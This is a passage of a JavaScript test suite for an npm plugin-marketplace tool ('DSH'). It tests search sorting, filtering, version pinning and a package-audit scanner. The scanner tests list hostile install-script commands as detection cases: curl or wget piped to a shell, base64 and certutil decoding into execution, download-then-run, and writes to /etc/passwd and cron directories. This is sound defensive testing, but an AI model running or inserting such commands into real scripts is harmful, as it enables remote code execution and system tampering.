    versions: { '1.0.0': {}, '2.0.0-beta.1': {} },
  }), async () => {
    const d = await H.detailTool.execute({ name: 'dsh-b' }, {})
    assert.equal(d.homepage, 'https://example.test')
    assert.equal(d.repository, 'https://github.com/owner/repo')
    assert.equal(d.repoHost, 'github.com')
    assert.equal(d.stars, '')
    assert.equal(d.forks, '')
    assert.equal(d.pushedAt, '')
    assert.equal(d.lifecycle, 'unknown')
    assert.equal(d.stableVersion, '1.0.0')
    assert.deepEqual(d.prereleaseVersions, ['2.0.0-beta.1'])
    const rendered = H.detailTool.output.render({ name: 'dsh-b' }, d)[0].text
    assert.ok(rendered.includes('稳定版：1.0.0') && rendered.includes('预发布版：2.0.0-beta.1'))
    assert.ok(rendered.includes('stars：未获取') && rendered.includes('维护状态：未获取'))
  })
})

// ---------- #4 生命周期与陈旧标记 ----------
test('stalenessOf: >365 天 stale、>180 天 aging、其余 active，无法判定 unknown', () => {
  const daysAgo = (d) => new Date(Date.now() - d * 86400000).toISOString()
  assert.equal(H.stalenessOf(daysAgo(400), ''), 'stale')
  assert.equal(H.stalenessOf(daysAgo(200), ''), 'aging')
  assert.equal(H.stalenessOf(daysAgo(10), ''), 'active')
  assert.equal(H.stalenessOf('', daysAgo(500)), 'stale', 'pushedAt 缺失时回退 updated')
  assert.equal(H.stalenessOf('', 'not-a-date'), 'unknown')
  assert.equal(H.stalenessOf(undefined, undefined), 'unknown')
  assert.equal(H.stalenessOf(new Date(Date.now() + 10 * 86400000).toISOString()), 'unknown')
})

// ---------- #6 多维排序 / #7 组合筛选 ----------
test('searchTool: sort / verifiedOnly / category / scanned / filters 组合生效', async () => {
  const now = Date.now()
  const recent = new Date(now - 5 * 86400000).toISOString()
  const aging = new Date(now - 250 * 86400000).toISOString()
  const objects = [
    { downloads: { weekly: 100 }, package: { name: 'dsh-zebra', version: '1.0.0', date: recent, description: 'a browser tool', keywords: ['dsh-plugin'], links: { repository: 'github:o/z' } } },
    { downloads: { weekly: 999 }, package: { name: 'dsh-alpha', version: '1.0.0', date: aging, description: 'old skill', keywords: ['dsh-plugin'], links: { repository: 'git@github.com:o/a.git' } } },
    { downloads: { weekly: 50 }, package: { name: 'dsh-beta', version: '1.0.0', date: recent, description: 'browser skill', keywords: ['skill.md'], links: { repository: 'https://random.example.test/o/b' } } },
    { downloads: { weekly: 10 }, package: { name: 'other-pkg', version: '1.0.0', date: recent, description: 'plain npm package' } },
  ]
  await withFetch(async () => jsonResponse({ total: objects.length, objects }), async () => {
    const byWeekly = await H.searchTool.execute({ query: 'dsh', dshOnly: false, sort: 'weekly' }, {})
    assert.deepEqual(byWeekly.plugins.map(p => p.name), ['dsh-alpha', 'dsh-zebra', 'dsh-beta', 'other-pkg'])
    assert.equal(byWeekly.scanned, 4)
    assert.equal(byWeekly.sort, 'weekly')
    assert.equal(byWeekly.filters.scanned, 4)

    const byName = await H.searchTool.execute({ query: 'dsh', dshOnly: false, sort: 'name' }, {})
    assert.deepEqual(byName.plugins.map(p => p.name), ['dsh-alpha', 'dsh-beta', 'dsh-zebra', 'other-pkg'])

    const byUpdated = await H.searchTool.execute({ query: 'dsh', dshOnly: false, sort: 'updated' }, {})
    assert.equal(byUpdated.plugins[0].name, 'dsh-zebra')

    const byActive = await H.searchTool.execute({ query: 'dsh', dshOnly: false, sort: 'active' }, {})
    assert.equal(byActive.plugins.at(-1).name, 'dsh-alpha', 'aging 排在 active 之后')

    const verified = await H.searchTool.execute({ query: 'dsh', dshOnly: false, verifiedOnly: true }, {})
    assert.deepEqual(verified.plugins.map(p => p.name), ['dsh-alpha', 'dsh-zebra'])
    assert.equal(verified.filters.verifiedOnly, true)

    const category = await H.searchTool.execute({ query: 'dsh', dshOnly: false, category: '技能' }, {})
    assert.deepEqual(category.plugins.map(p => p.name), ['dsh-alpha', 'dsh-beta'])
    assert.equal(category.filters.category, 'skill')

    const combined = await H.searchTool.execute({ query: 'dsh', dshOnly: true, verifiedOnly: true, category: 'browser', sort: 'name' }, {})
    assert.deepEqual(combined.plugins.map(p => p.name), ['dsh-zebra'])
    assert.equal(combined.filters.dshOnly, true)

    const rendered = H.searchTool.output.render({ query: 'dsh' }, combined)[0].text
    assert.ok(rendered.includes('排序口径：包名升序'))
    assert.ok(rendered.includes('DSH 生态、可信仓库来源、分类=browser'))
    await assert.rejects(() => H.searchTool.execute({ query: 'dsh', category: 'no-such-category' }, {}), /不支持的 category/)
  })
})

// ---------- #13 跨格式清单识别 ----------
test('isDshRelated: 识别跨 Agent 生态清单信号，且不误收泛化 plugin.json', () => {
  const objOf = (p) => ({ package: p })
  for (const p of [
    { name: 'claude-tools', keywords: ['.claude-plugin'], description: 'tools' },
    { name: 'codex-kit', keywords: ['.codex-plugin'] },
    { name: 'mcp-bridge', description: 'supports mcp.json manifests' },
    { name: 'agent-skills', keywords: ['skill.md'] },
    { name: 'my-plugin', keywords: ['claude-plugin'] },
    { name: 'x', keywords: ['dsh-plugin'] },
  ]) {
    assert.equal(H.isDshRelated(objOf(p)), true, p.name)
  }
  assert.equal(H.isDshRelated(objOf({ name: 'jquery-ui', keywords: ['plugin.json'], description: 'frontend widget' })), false)
  assert.equal(H.isDshRelated(objOf({ name: 'lodash', keywords: ['utility'] })), false)
  const signals = H.crossManifestSignals({ name: 'kit', keywords: ['.claude-plugin', 'mcp.json', 'skill.md'] })
  assert.ok(signals.includes('claude-plugin') && signals.includes('mcp.json') && signals.includes('skill.md'))
})

test('searchTool.render: 跨格式清单标注「兼容多 Agent 生态」并标注维护停滞', () => {
  const output = {
    ok: true, query: 'agent', total: 1, rawTotal: 1, scanned: 1,
    dshOnly: true, sort: 'weekly', filters: { dshOnly: true, category: '', verifiedOnly: false },
    plugins: [{
      name: 'claude-kit', version: '1.0.0', description: 'agent kit', weeklyDownloads: 5,
      lifecycle: 'stale', crossManifest: ['.claude-plugin', 'mcp.json'], repoHost: 'github.com',
    }],
  }
  const rendered = H.searchTool.output.render({ query: 'agent' }, output)[0].text
  assert.ok(rendered.includes('兼容多 Agent 生态'))
  assert.ok(rendered.includes('维护停滞'))
  assert.ok(rendered.includes('来源 github.com'))
})

// ---------- #14 版本 pin 与回滚引导 ----------
test('installTool.execute: 可选 version 精确锁定 + 回退上一版本与 dsh-undo-savepoint 指引', async () => {
  let requestedUrl = ''
  await withFetch(async (url) => {
    requestedUrl = String(url)
    return jsonResponse({ name: 'dsh-demo', version: '1.2.3', license: 'MIT' })
  }, async () => {
    const result = await H.installTool.execute({ name: 'dsh-demo', version: '1.2.3' }, {})
    assert.equal(result.ok, true)
    assert.equal(result.spec, 'dsh-demo@1.2.3')
    assert.equal(result.pinned, true)
    assert.ok(requestedUrl.includes('/dsh-demo/1.2.3'))
    assert.ok(result.rollback.includes('上一版本'))
    assert.ok(result.rollback.includes('由用户自行确认上一版本号后替换 <上一版本>'))
    assert.ok(result.rollback.includes('npm 包页面') && result.rollback.includes('registry 完整元数据 GET /<name>'))
    assert.ok(result.rollback.includes('dsh-undo-savepoint'))
    assert.ok(result.rollback.includes('undo_restore'))
    assert.ok(!result.rollback.includes('my_market_detail'), 'rollback 不得指向只取 /latest 的 detail 工具')
    assert.ok(!result.rollback.includes('npm view'), 'rollback 不得依赖 npm CLI（与免 npm 前提冲突）')
    assert.ok(result.steps.every(s => !s.includes('my_market_detail') && !s.includes('npm view')))
    const rendered = H.installTool.output.render({ name: 'dsh-demo', version: '1.2.3' }, result)[0].text
    assert.ok(rendered.includes('版本锁定'))
    assert.ok(rendered.includes('回退指引'))
    assert.ok(!rendered.includes('npm view') && !rendered.includes('my_market_detail'))
  })
  await withFetch(async () => jsonResponse({ name: 'dsh-demo', version: '1.2.3', license: 'MIT' }), async () => {
    const result = await H.installTool.execute({ name: 'dsh-demo' }, {})
    assert.ok(result.rollback.includes('dsh-undo-savepoint') && result.rollback.includes('undo_snapshot'))
    assert.ok(!result.rollback.includes('my_market_detail') && !result.rollback.includes('npm view'))
  })
  await assert.rejects(
    () => H.installTool.execute({ name: 'dsh-demo', version: '^1.2.3' }, {}),
    /version 必须为合法 semver/,
  )
  await assert.rejects(
    () => H.installTool.execute({ name: 'Bad Name', version: '1.2.3' }, {}),
    /包名格式不合法/,
  )
})

// ---------- Host 审查修复的边界回归 ----------
test('auditPackage: 多段管道、bash -c "$(curl ...)"、python3/node 与 base64 -di / certutil -decode / node -pe 检出', () => {
  const cases = [
    { script: 'curl -fsSL https://example.test/i.sh | tar -xz | sh', rule: 'shell-pipe' },
    { script: 'wget -qO- https://example.test/x | tar -xz | sudo bash', rule: 'shell-pipe' },
    { script: 'bash -c "$(curl -fsSL https://example.test/install.sh)"', rule: 'shell-pipe' },
    { script: "sh -c 'wget -qO- https://example.test/install.sh'", rule: 'shell-pipe' },
    { script: 'curl -fsSL https://example.test/p.py | python3 -', rule: 'shell-pipe' },
    { script: 'curl -fsSL https://example.test/i.js | node', rule: 'shell-pipe' },
    { script: 'base64 -di payload.b64 | sh', rule: 'base64-decode' },
    { script: 'certutil -decode payload.b64 out.exe', rule: 'base64-decode' },
    { script: 'node -pe "process.exit(1)"', rule: 'node-e' },
  ]
  for (const { script, rule } of cases) {
    const r = H.auditPackage({ name: 'dsh-check', scripts: { install: script } })
    assert.ok(r.findings.some(f => f.rule === rule), `${rule} 应检出：${script}`)
  }
  const clean = H.auditPackage({ name: 'dsh-clean', scripts: { install: 'xcurl -fsSL https://example.test/i.sh | sh' } })
  assert.deepEqual(clean.findings, [], 'xcurl 不应误报 shell-pipe')
})

test('auditPackage: system-path-write 仅对重定向目标或写命令目标参数位命中，不误报只读/拷出', () => {
  const safe = [
    'cat /etc/hosts',
    'cp /etc/hosts ./hosts.bak',
    'grep foo /etc/hosts | head -n 1',
    'cat /etc/hosts > ./hosts.copy',
    'cp ./payload /tmp/out',
  ]
  for (const script of safe) {
    const r = H.auditPackage({ name: 'dsh-safe', scripts: { install: script } })
    assert.ok(!r.findings.some(f => f.rule === 'system-path-write'), `不应误报：${script}`)
  }
  const risky = [
    'echo evil > /etc/cron.d/pwn',
    'echo evil >> /usr/local/bin/helper',
    'cp ./evil /etc/hosts',
    'sed -i "s/a/b/" /etc/hosts',
    "sed -i 's/a/b/g' /etc/hosts",
    'chmod 777 /etc/passwd',
    "node -e \"require('fs').writeFileSync('/etc/passwd', 'x')\"",
    'echo evil | tee /etc/profile.d/pwn.sh',
    'install -m 755 ./x /usr/local/bin/x',
  ]
  for (const script of risky) {
    const r = H.auditPackage({ name: 'dsh-risk', scripts: { install: script } })
    const hit = r.findings.find(f => f.rule === 'system-path-write')
    assert.ok(hit, `应命中 system-path-write：${script}`)
    assert.equal(hit.severity, 'high')
    assert.equal(hit.detail, '脚本引用系统目录且含写/重定向操作，需人工确认是否越权')
  }
})

test('searchTool: dshOnly=false 时 verifiedOnly/category 仍扩大上游取数 size', async () => {
  const urls = []
  await withFetch(async (url) => {
    urls.push(String(url))
    return jsonResponse({ total: 1, objects: [{ package: { name: 'plain-pkg', description: 'tools' } }] })
  }, async () => {
    await H.searchTool.execute({ query: 'x', dshOnly: false }, {})
    await H.searchTool.execute({ query: 'x', dshOnly: false, verifiedOnly: true }, {})
    await H.searchTool.execute({ query: 'x', dshOnly: false, category: 'utility' }, {})
    await H.searchTool.execute({ query: 'x', dshOnly: false, verifiedOnly: true, size: 3 }, {})
  })
  const sizes = urls.map(u => Number(new URL(u).searchParams.get('size')))
  assert.deepEqual(sizes, [10, 100, 100, 80], '默认 size=10 时取 min(250,max(80,100))=100；自定义 size=3 时取 80')
})

test('isDshRelated / crossManifestSignals: 泛化 plugin.json 需路径/文件名上下文，排除元工具包', () => {
  const objOf = (p) => ({ package: p })
  for (const p of [
    { name: 'mcp-plugin.json-validator', description: 'validate plugin.json manifests' },
    { name: 'plugin.json-schema-parser', keywords: ['plugin.json'] },
    { name: 'claude-plugin.json-linter', description: 'lint plugin.json files' },
    { name: 'plugin-json-docs', description: 'docs about plugin.json' },
  ]) {
    assert.deepEqual(H.crossManifestSignals(p), [], p.name)
    assert.equal(H.isDshRelated(objOf(p)), false, p.name)
  }
  for (const p of [
    { name: 'my-agent-kit', description: 'loads .claude-plugin/plugin.json' },
    { name: 'bridge', description: 'reads plugin.json manifest', keywords: ['claude'] },
  ]) {
    assert.ok(H.crossManifestSignals(p).includes('plugin.json'), p.name)
    assert.equal(H.isDshRelated(objOf(p)), true, p.name)
  }
})

test('isNarrowNodeRange: 按 || 拆段逐段判断，识别 ~ 与 x.y.z - x.y.z', () => {
  for (const r of ['20.1.0', '~20.1.0', '~20.1', '20.1.0 - 20.1.5', '>=20.1.0 <20.1.5', '20.1.0 || >=18 <22', '>=18 <22 || ~20.3.0']) {
    assert.equal(H.isNarrowNodeRange(r), true, r)
  }
  for (const r of ['>=18 <22', '^20.1.0', '>=18', '20.0.0 - 20.1.0', '']) {
    assert.equal(H.isNarrowNodeRange(r), false, r)
  }
})

test('pickNonNegInt / stalenessOf / CATEGORY_RE / depNames 文案的边界行为', () => {
  assert.equal(H.pickNonNegInt('  ', 7), 7)
  assert.equal(H.pickNonNegInt(' 42 ', 7), 42)
  assert.equal(H.pickNonNegInt(' ', '   '), '')
  const daysAgo = (d) => new Date(Date.now() - d * 86400000).toISOString()
  assert.equal(H.stalenessOf(new Date(Date.now() + 30 * 86400000).toISOString(), daysAgo(400)), 'stale')
  for (const [key, v] of [['plugin', 'dsh-plugins'], ['skill', 'skills'], ['memory', 'memories'], ['utility', 'tools'], ['browser', 'browsers']]) {
    assert.equal(H.CATEGORY_RE[key].test(v), true, `${key}: ${v}`)
  }
  assert.equal(H.CATEGORY_RE.plugin.test('xplugin'), false)
  const deps = {}
  const dev = {}
  for (let i = 0; i < 70; i++) deps[`runtime-${i}`] = '1.0.0'
  for (let i = 0; i < 20; i++) dev[`dev-${i}`] = '1.0.0'
  const r = H.auditPackage({ name: 'dsh-deps', dependencies: deps, devDependencies: dev })
  const detail = r.findings.find(f => f.rule === 'too-many-deps').detail
  assert.ok(detail.includes('90') && detail.includes('运行/可选依赖 70 项') && detail.includes('devDependencies 20 项'), detail)
})

test('detailTool: stableVersion 按 semver 选最高稳定版而非插入序首项', async () => {
  await withFetch(async () => jsonResponse({
    name: 'dsh-multi', version: '1.0.0',
    'dist-tags': { latest: '1.0.0', next: '11.0.0-beta.1' },
    versions: { '1.0.0': {}, '10.0.0': {}, '2.0.0': {}, '11.0.0-beta.1': {} },
  }), async () => {
    const d = await H.detailTool.execute({ name: 'dsh-multi' }, {})
    assert.equal(d.stableVersion, '10.0.0')
    assert.deepEqual(d.prereleaseVersions, ['11.0.0-beta.1'])
  })
})

// ---------- 4 工具 output.schema 契约 ----------
// DSH 运行时 validateJsonSchemaValue 只接受单一 type 字符串，不接受 type 数组；
// 且 execute 返回值必须与声明的 type 一致，否则抛 ToolOutputError。
const DSH_SCHEMA_TYPES = new Set(['object', 'array', 'string', 'integer', 'number', 'boolean', 'null'])
const TOOLS = [H.searchTool, H.detailTool, H.installTool, H.githubTool]

function walkSchema(schema, path, visit) {
  if (!schema || typeof schema !== 'object') return
  visit(schema, path)
  if (schema.properties && typeof schema.properties === 'object') {
    for (const [k, v] of Object.entries(schema.properties)) walkSchema(v, `${path}.${k}`, visit)
  }
  if (schema.items) walkSchema(schema.items, `${path}[]`, visit)
}

function assertValueMatchesSchema(value, schema, path) {
  if (!schema || typeof schema !== 'object') return
  const t = schema.type
  if (t === 'string') assert.equal(typeof value, 'string', `${path} 应为 string，实际 ${typeof value}`)
  else if (t === 'boolean') assert.equal(typeof value, 'boolean', `${path} 应为 boolean，实际 ${typeof value}`)
  else if (t === 'integer') assert.ok(Number.isInteger(value), `${path} 应为 integer，实际 ${JSON.stringify(value)}`)
  else if (t === 'number') assert.equal(typeof value, 'number', `${path} 应为 number，实际 ${typeof value}`)
  else if (t === 'object') assert.ok(value !== null && typeof value === 'object' && !Array.isArray(value), `${path} 应为 object，实际 ${JSON.stringify(value)}`)
  else if (t === 'array') assert.ok(Array.isArray(value), `${path} 应为 array，实际 ${JSON.stringify(value)}`)
  else if (t === 'null') assert.equal(value, null, `${path} 应为 null`)
  if (Array.isArray(value) && schema.items) {
    value.forEach((item, i) => assertValueMatchesSchema(item, schema.items, `${path}[${i}]`))
  } else if (value !== null && typeof value === 'object' && !Array.isArray(value) && schema.properties) {
    for (const [k, sub] of Object.entries(schema.properties)) {
      if (Object.prototype.hasOwnProperty.call(value, k)) {
        assertValueMatchesSchema(value[k], sub, `${path}.${k}`)
      }
    }
  }
}

test('4 个工具 output.schema 只用 DSH 支持的单一 type 字符串（无 type 数组）', () => {
  for (const tool of TOOLS) {
    const schema = tool.output.schema
    assert.equal(schema.type, 'object', `${tool.name} 根 schema 应为 object`)
    walkSchema(schema, tool.name, (node, path) => {
      assert.equal(Array.isArray(node.type), false, `${path} 不得使用 type 数组`)
      assert.equal(typeof node.type, 'string', `${path} 必须声明单一 type 字符串`)
      assert.ok(DSH_SCHEMA_TYPES.has(node.type), `${path} 使用了 DSH 不支持的 type: ${node.type}`)
    })
  }
})

test('4 工具 output.schema 与 execute 实际返回值一致（stars/forks 有值与缺失两态）', async () => {
  for (const withCounts of [true, false]) {
    await withFetch(async (url) => {
      const u = String(url)
      if (u.includes('api.github.com')) {
        return jsonResponse({
          total_count: 1,
          items: [{
            full_name: 'owner/dsh-demo', description: 'dsh plugin',
            stargazers_count: 12, html_url: 'https://github.com/owner/dsh-demo',
            updated_at: new Date().toISOString(),
          }],
        })
      }
      const pkg = {
        name: 'dsh-demo', version: '1.0.0', description: 'dsh plugin', license: 'MIT',
        keywords: ['dsh-plugin'], links: { repository: 'github:owner/dsh-demo' },
        ...(withCounts ? { stars: 42, forks: 7 } : {}),
      }
      if (u.includes('/search')) return jsonResponse({ total: 1, objects: [{ downloads: { weekly: 10 }, package: pkg }] })
      return jsonResponse(pkg)
    }, async () => {
      const results = await Promise.all([
        H.searchTool.execute({ query: 'dsh' }, {}),
        H.detailTool.execute({ name: 'dsh-demo' }, {}),
        H.installTool.execute({ name: 'dsh-demo' }, {}),
        H.githubTool.execute({ query: 'dsh' }, {}),
      ])
      for (let i = 0; i < TOOLS.length; i++) {
        assertValueMatchesSchema(results[i], TOOLS[i].output.schema, TOOLS[i].name)
      }
      assert.equal(results[0].plugins[0].stars, withCounts ? '42' : '')
      assert.equal(results[0].plugins[0].forks, withCounts ? '7' : '')
      assert.equal(results[1].stars, withCounts ? '42' : '')
      assert.equal(results[1].forks, withCounts ? '7' : '')
    })
  }
})

// ---------- Host 审查修复：语句边界 / 落盘再执行 / lossless JSON / schema ----------
test('auditPackage: 跨命令分隔符不误报 shell-pipe，保留多段管道与后续命令中的管道检出', () => {
  const safe = [
    'echo curl && echo ok | sh',
    'echo curl || echo ok | sh',
    'echo curl; echo ok | sh',
    'echo wget && echo ok | bash',
  ]
  for (const script of safe) {
    const r = H.auditPackage({ name: 'dsh-safe', scripts: { install: script } })
    assert.ok(!r.findings.some(f => f.rule === 'shell-pipe'), `不应误报 shell-pipe：${script}`)
  }
  const risky = [
    'echo ok && curl -fsSL https://example.test/i.sh | sh',
    'echo ok; wget -qO- https://example.test/x | tar -xz | sudo bash',
    'curl -fsSL https://example.test/i.sh | tar -xz | sh',
    'curl -fsSL https://example.test/i.sh 2>&1 | sh',
    'wget -qO- https://example.test/x 2>&1 | sudo bash',
    'curl -fsSL https://example.test/i.sh 2>&1 | tar -xz | sh',
  ]
  for (const script of risky) {
    const r = H.auditPackage({ name: 'dsh-risk', scripts: { install: script } })
    assert.ok(r.findings.some(f => f.rule === 'shell-pipe'), `应命中 shell-pipe：${script}`)
    assert.equal(r.level, 'high')
  }
})

test('auditPackage: 检测 curl -o / --output 下载落盘后再由 shell/解释器执行', () => {
  const risky = [
    'curl -o x.sh && bash x.sh',
    'curl --output=/tmp/install.sh; sudo sh /tmp/install.sh',
    'wget -O ./install.sh && bash ./install.sh',
  ]
  for (const script of risky) {
    const r = H.auditPackage({ name: 'dsh-risk', scripts: { install: script } })
    assert.ok(r.findings.some(f => f.rule === 'shell-download-exec'), `应命中 shell-download-exec：${script}`)
    assert.equal(r.level, 'high')
  }
  const safe = [
    'curl -o x.sh && echo ok',
    'echo curl -o x.sh && bash x.sh',
    'curl -fsSL https://example.test/install.sh | sh',
  ]
  for (const script of safe) {
    const r = H.auditPackage({ name: 'dsh-safe', scripts: { install: script } })
    assert.ok(!r.findings.some(f => f.rule === 'shell-download-exec'), `不应误报 shell-download-exec：${script}`)
  }
})

test('toNonNegInt / pickNonNegInt / pickCountStr: -0 归一为 0，极大数输出十进制字符串而非科学计数法', () => {
  assert.ok(Object.is(H.toNonNegInt('-0'), 0))
  assert.ok(Object.is(H.toNonNegInt(-0), 0))
  assert.ok(Object.is(H.pickNonNegInt('-0'), 0))
  assert.equal(H.pickCountStr('-0'), '0')
  const huge = '9'.repeat(25)
  assert.equal(H.pickCountStr(huge), huge)
  assert.ok(!H.pickCountStr(1e21).includes('e'), '1e21 不应输出科学计数法')
  assert.equal(H.pickCountStr(1e21), String(Number.MAX_SAFE_INTEGER))
})

test('detailTool: 请求 URL 以 /latest 结尾且 /latest 响应下 stableVersion 为空', async () => {
  let requested = ''
  await withFetch(async (url) => {
    requested = String(url)
    return jsonResponse({ name: 'dsh-b', version: '1.0.0', license: 'MIT' })
  }, async () => {
    const d = await H.detailTool.execute({ name: 'dsh-b' }, {})
    assert.ok(requested.endsWith('/dsh-b/latest'), requested)
    assert.equal(d.stableVersion, '')
    assert.deepEqual(d.prereleaseVersions, [])
    assert.equal(d.published, '')
  })
})

test('installTool.description: 如实说明仅读取 engines.dsh，不自动判断兼容性', () => {
  assert.ok(H.installTool.description.includes('读取 engines.dsh 要求（不自动判断与当前 DSH 的兼容性）'))
  assert.ok(!H.installTool.description.includes('版本/许可证/DSH 兼容性'))
})

test('4 工具 parameters 与 output.schema 直接通过 DSH assertSupportedJsonSchema 校验', () => {
  for (const tool of TOOLS) {
    assert.doesNotThrow(() => assertSupportedJsonSchema(tool.parameters), `${tool.name}.parameters`)
    assert.doesNotThrow(() => assertSupportedJsonSchema(tool.output.schema), `${tool.name}.output.schema`)
  }
  // 反向验证：校验器确实会拒绝 DSH 不支持的 type 数组
  assert.throws(() => assertSupportedJsonSchema({ type: 'object', properties: { x: { type: ['string', 'null'] } } }))
})
